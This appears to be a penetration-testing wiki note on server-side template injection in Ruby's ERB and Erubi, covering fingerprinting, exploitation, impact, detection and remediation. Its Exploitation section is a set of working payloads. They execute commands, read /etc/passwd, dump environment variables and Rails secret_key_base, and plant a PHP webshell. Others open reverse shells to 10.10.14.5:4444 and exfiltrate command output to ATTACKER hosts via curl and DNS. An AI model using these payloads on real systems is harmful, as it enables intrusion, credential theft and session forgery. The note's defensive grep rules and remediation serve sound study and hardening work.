# SSTI in ERB

ERB (Embedded RuBy) compiles a template into ordinary Ruby source and `eval`s it, so any template text an attacker controls is arbitrary Ruby code with no expression sandbox standing in the way.

> [!warning] Authorised use only
> The payloads below execute operating-system commands on the target host. Run them only against systems you own or have explicit, written permission to test. `<%= \`id\` %>` on a production Rails host is a real intrusion, not a probe.

---

## Overview

ERB ships in the Ruby standard library (`require 'erb'`). Unlike Jinja2 or Twig, it defines **no expression language of its own** — the text between `<%` and `%>` is passed through to the Ruby parser verbatim. There is no attribute allow-list to defeat, no object-traversal chain to build, and no sandbox to escape. If you control template source, you control the process.

The mechanism is visible in one line. `ERB#src` returns the Ruby program the template compiles to:

```ruby
require 'erb'
puts ERB.new("Hi <%= name %>!<% x=1 %>").src
```

```text
#coding:UTF-8
_erbout = +''; _erbout.<< "Hi ".freeze; _erbout.<<(( name ).to_s); _erbout.<< "!".freeze;  x=1 ; _erbout
```

*(Verified on Ruby 3.3.8, `erb` library 4.0.3.)*

`ERB#result(binding)` then `eval`s that string. Whatever sat inside `<%= %>` becomes an expression spliced into a Ruby program — which is why `<%= \`id\` %>` is not an "escape" but simply the intended behaviour of the library applied to attacker-supplied source.

### Tag syntax

| Tag | Meaning |
|---|---|
| `<% ruby %>` | Execute, discard result (statements, loops, assignments) |
| `<%= ruby %>` | Execute and insert the result into output |
| `<%== ruby %>` | Insert **unescaped** (Rails/Erubi only — an XSS sink, not stock ERB) |
| `<%# comment %>` | Comment, not executed |
| `<%%` / `%%>` | Literal `<%` / `%>` |
| `-%>` / `<%-` | Trim surrounding newline/indent (requires `trim_mode:`) |

### The vulnerable sinks

```ruby
# VULNERABLE — user string becomes template SOURCE
ERB.new(params[:template]).result(binding)
ERB.new("Hello #{params[:name]}").result(binding)     # interpolated in, then compiled

# VULNERABLE — Rails: `inline:` compiles the string as ERB
render inline: params[:body]
render inline: "Welcome #{current_user.display_name}"  # stored SSTI if display_name is user-set

# SAFE — the template is a fixed literal, input is bound data
ERB.new("Hello <%= name %>").result_with_hash(name: params[:name])
render plain: params[:name]
```

> [!note] `result_with_hash` binds *variables*, not *templates*
> `ERB#result_with_hash(hash)` gives the template a fresh binding containing only the hash keys, which is a genuine improvement over leaking the caller's `binding`. It does **not** sandbox the template: the compiled source still runs with full Ruby capability. Verified: `ERB.new("hello <%= name %> <%= \`echo pwn\`.strip %>").result_with_hash(name: "bob")` returns `hello bob pwn`.

---

## Detection and fingerprinting

ERB uses `<% %>` delimiters, which it shares with EJS (Node) and JSP (Java). Two probes separate them.

**1. Confirm evaluation.**

```http
GET /preview?tpl=%3C%25%3D%207*7%20%25%3E HTTP/1.1
Host: target.example
```

```http
HTTP/1.1 200 OK
Content-Type: text/html; charset=utf-8
Content-Length: 2

49
```

**2. Separate Ruby from JavaScript/Java.** Ruby's `Integer#*` refuses a String operand, while `String#*` repeats. This asymmetry is a reliable Ruby tell:

| Probe | Ruby / ERB | Notes |
|---|---|---|
| `<%= '7'*7 %>` | `7777777` | `String#*` repeats |
| `<%= 7*'7' %>` | `TypeError: String can't be coerced into Integer` | JS/EJS would return `49` |
| `<%= 1.class %>` | `Integer` | JS returns `undefined`/error |
| `<%= RUBY_VERSION %>` | e.g. `3.3.8` | Definitive |

*(All four verified locally against Ruby 3.3.8.)*

**3. Error fingerprint.** PortSwigger's Web Security Academy uses exactly this trick for ERB: submitting an invalid expression such as `<%=foobar%>` raises a Ruby error whose text names the engine and language:

```text
NameError: undefined local variable or method `foobar' for main
```

A stack frame labelled `(erb):1:in ...` or a path through `erb.rb` / `erubi.rb` confirms the engine outright.

---

## Exploitation

Every one of these is plain Ruby; pick whichever survives the application's output filtering.

```erb
<%= 7*7 %>
<%= system("id") %>
<%= `id` %>
<%= IO.popen('id').readlines() %>
<%= require 'open3'; Open3.capture2('id') %>
```

Fuller primitives once execution is confirmed:

```erb
<%# Command output, trimmed for clean reflection %>
<%= `id`.strip %>
<%= %x(uname -a) %>
<%= Open3.capture2e('cat /etc/passwd')[0] %>

<%# Arbitrary file read / write %>
<%= File.read('/etc/passwd') %>
<%= File.write('/tmp/pwn', 'x') %>
<%= Dir.entries('/var/www') %>

<%# Environment — cloud creds, DB URLs, secret_key_base %>
<%= ENV.to_h %>
<%= ENV['DATABASE_URL'] %>

<%# Statement form: no output needed, useful for side effects %>
<% File.write('/var/www/html/s.php', '<?php system($_GET["c"]); ?>') %>
```

### Rails-specific escalation

If the injection lands inside a Rails process, the whole application object graph is in scope:

```erb
<%= Rails.application.config.secret_key_base %>
<%= Rails.application.credentials.config %>
<%= User.first.attributes %>
<%= ActiveRecord::Base.connection.execute("select current_user").to_a %>
```

`secret_key_base` is the highest-value single item: it signs Rails cookies, so leaking it converts SSTI into permanent session forgery even after the template hole is patched.

### Reverse shell

```erb
<% require 'socket'
   s = TCPSocket.new('10.10.14.5', 4444)
   [0,1,2].each { |fd| $stdin.reopen(s) if fd==0 }
   exec 'sh -i <&3 >&3 2>&3' %>
```

A more portable one-liner that avoids multi-line templates:

```erb
<%= system("bash -c 'bash -i >& /dev/tcp/10.10.14.5/4444 0>&1'") %>
```

### Blind ERB

When the render happens in a mailer, a PDF job, or a background worker, nothing is reflected. Confirm out-of-band:

```erb
<%# DNS callback — survives egress filters that block outbound HTTP %>
<%= `nslookup $(hostname).ATTACKER.oast.site` %>

<%# HTTP exfil of command output %>
<%= `curl -s -d "$(id | base64 -w0)" http://ATTACKER/` %>

<%# Pure-Ruby callback, no shell binary required %>
<% require 'net/http'; Net::HTTP.get(URI("http://ATTACKER/#{`id`.bytes.sum}")) %>

<%# Time-based confirmation when even DNS is blocked %>
<% sleep 10 %>
```

---

## Erubi and Rails

Rails has not used stock `ERB` for view compilation since Rails 5.1; it uses **Erubi**, a faster ERB-compatible compiler. The security model is identical — Erubi also emits Ruby source that is then evaluated:

```ruby
require 'erubi'
eval(Erubi::Engine.new("<%= 7*7 %> <%= `id`.strip %>").src)
# => "49 uid=1002(...)"
```

*(Verified with erubi 1.13.1 on Ruby 3.3.8.)*

The practical difference for a tester is only in the fingerprint: Erubi stack frames mention `erubi` and Rails' `ActionView::Template`, and Rails' default `<%= %>` output is HTML-escaped while `<%== %>` and `raw()` are not.

---

## Impact

| Consequence | Detail |
|---|---|
| Remote code execution | Immediate and unconditional — ERB has no sandbox, so a single `<%= \`cmd\` %>` is RCE |
| Arbitrary file read/write | `File.read` / `File.write` at the web user's privilege; webshell drop into a served directory |
| Credential disclosure | `ENV`, `Rails.application.credentials`, `secret_key_base`, `DATABASE_URL` |
| Persistent session forgery | Leaked `secret_key_base` lets an attacker mint valid signed/encrypted Rails cookies indefinitely |
| Database access | `ActiveRecord::Base.connection.execute` runs SQL without touching an HTTP parameter |
| Internal network pivot | `Net::HTTP` / `TCPSocket` from inside the trust boundary (see [[Blind-SSRF]]) |
| Stored / second-order variants | A profile field rendered via `render inline:` fires on every later page view, for every viewer |

---

## Detection

**For defenders — code review.** These are the only sinks that matter; grep for them first:

```bash
# Template source built from anything dynamic
grep -rnE 'ERB\.new\s*\(' app/ lib/ | grep -vE 'ERB\.new\s*\(\s*(File\.read|"[^"#]*"|'"'"'[^'"'"']*'"'"')\s*[),]'
grep -rn 'render\s\+inline:'            app/
grep -rn 'render\s\+template:\s*params' app/
grep -rn 'Erubi::Engine\.new'           app/ lib/
grep -rn '\.result(binding)'            app/ lib/

# Interpolation INTO a template literal — the subtle case
grep -rnE 'ERB\.new\("[^"]*#\{' app/ lib/
```

Note the shape of the bug: `ERB.new("Hello #{name}")` is vulnerable while `ERB.new("Hello <%= name %>")` is not. The `#{}` runs *before* compilation, so the user string becomes template source.

**Runtime signals.**

- Ruby exceptions in application logs whose backtrace passes through `erb.rb`, `erubi.rb`, or `(erb):N` — especially `NameError`, `SyntaxError`, and `TypeError` raised from a request-handling thread.
- `SyntaxError: unexpected end-of-input` or `unexpected token` from a view render is a near-certain sign someone is fuzzing template delimiters.
- The web worker spawning `sh`, `bash`, `curl`, `nslookup`, `id`, or `whoami`. A Rails app should essentially never fork a shell; alert on any `execve` from the Ruby process (auditd, Falco, or EDR process telemetry).
- Outbound DNS from the app server to a domain with a random or host-derived label — the blind-SSTI callback pattern.
- WAF/IDS signatures for `<%`, `%>`, `<%=`, and Ruby gadget strings (`IO.popen`, `Open3`, `%x(`, `ENV[`, `secret_key_base`) in request parameters, with the caveat that `<%` is also common in benign ASP/JSP-flavoured content.

**For testers.** Run the two-probe sequence (`<%= 7*7 %>` then `<%= 7*'7' %>`) on every reflected parameter, then repeat it on inputs that are *stored* and rendered elsewhere — display names, email signatures, invoice line items, report titles. See [[Detecting-SSTI]] for the full probe matrix and [[SSTI-Tooling]] for automating it with SSTImap's `Erb` plugin.

---

## Remediation

1. **Never build template source from input.** Templates must be static files or fixed literals; user data enters only as bound variables.

   ```ruby
   # Do
   @greeting = params[:name]          # then <%= @greeting %> in a .erb file
   ERB.new(File.read("t.erb")).result_with_hash(name: params[:name])

   # Don't
   ERB.new("Hello #{params[:name]}").result(binding)
   render inline: params[:body]
   ```

2. **Ban `render inline:` in Rails** with a lint rule. There is no safe use of it that a static view file cannot cover.

3. **If users genuinely must author templates**, do not use ERB — use a template language with no host-language escape hatch. **Liquid** (Shopify) is the standard Ruby answer: its expression grammar cannot call arbitrary methods, and objects are exposed only through explicit `Liquid::Drop` subclasses.

   ```ruby
   Liquid::Template.parse(user_supplied).render("name" => current_user.name)
   ```

4. **Do not rely on `$SAFE`.** Ruby's taint/`$SAFE` mechanism was removed as a security feature in Ruby 3.0. Assigning `$SAFE = 1` on Ruby 3.3.8 succeeds silently and changes nothing — `'x'.respond_to?(:taint)` is `false`, and an ERB backtick payload still executes. Any guidance recommending `ERB.new(str, safe_level)` predates this; the `safe_level` positional argument is deprecated.

5. **Contain the blast radius**, because ERB SSTI is unconditionally RCE:
   - Run the app as an unprivileged user with a read-only application directory.
   - Deny egress by default from the app tier so blind callbacks fail.
   - Rotate `secret_key_base` after any suspected template injection, since leakage is silent and permanent.
   - Restrict outbound process execution (seccomp/AppArmor profile forbidding `execve` of shells).

6. **Escape on output separately.** `<%==` and `raw()` disable HTML escaping and produce [[Cross-Site-Scripting(XSS)]], a different bug from SSTI — do not conflate the two fixes.

---

## References

- [PortSwigger Web Security Academy — Server-side template injection](https://portswigger.net/web-security/server-side-template-injection) — the detect/identify/exploit methodology, including the `<%=foobar%>` ERB error-message fingerprint.
- [Ruby documentation — `ERB`](https://docs.ruby-lang.org/en/3.3/ERB.html) — `ERB.new` signature, `trim_mode:`, `result`, `result_with_hash`, and the note that "Passing safe_level with the 2nd argument of ERB.new is deprecated."
- [Erubi](https://github.com/jeremyevans/erubi) — the ERB compiler Rails uses for view rendering.
- [Rails Security Guide](https://guides.rubyonrails.org/security.html) — `secret_key_base` handling and session integrity.
- [Liquid](https://shopify.github.io/liquid/) — sandboxed template language for user-authored Ruby templates.
- [PayloadsAllTheThings — SSTI (Ruby)](https://github.com/swisskyrepo/PayloadsAllTheThings/blob/master/Server%20Side%20Template%20Injection/Ruby.md)

---

## Related

- [[Server-Side-Template-Injection(SSTI)]] — the hub note for the SSTI class and engine-selection flow.
- [[Detecting-SSTI]] — polyglot and per-delimiter probes for finding the injection point before fingerprinting.
- [[SSTI-Tooling]] — automating ERB detection and exploitation with SSTImap's `Erb` and `Slim` plugins.
- [[SSTI-Sandbox-Escapes]] — why ERB has nothing to escape, and what engines that *do* sandbox get wrong.
- [[SSTI-in-Handlebars]] — the opposite extreme: a logic-less engine where RCE needs a prototype-chain walk.
- [[Code-Injection]] — the general class of injecting host-language code, of which ERB SSTI is the template-shaped case.
- [[OS-Command-Injection]] — where the payload lands once `system`/backticks are reached.
- [[Blind-SSRF]] — the out-of-band confirmation techniques reused for blind ERB.
- [[Cross-Site-Scripting(XSS)]] — the distinct client-side bug caused by `<%==` and `raw()`.
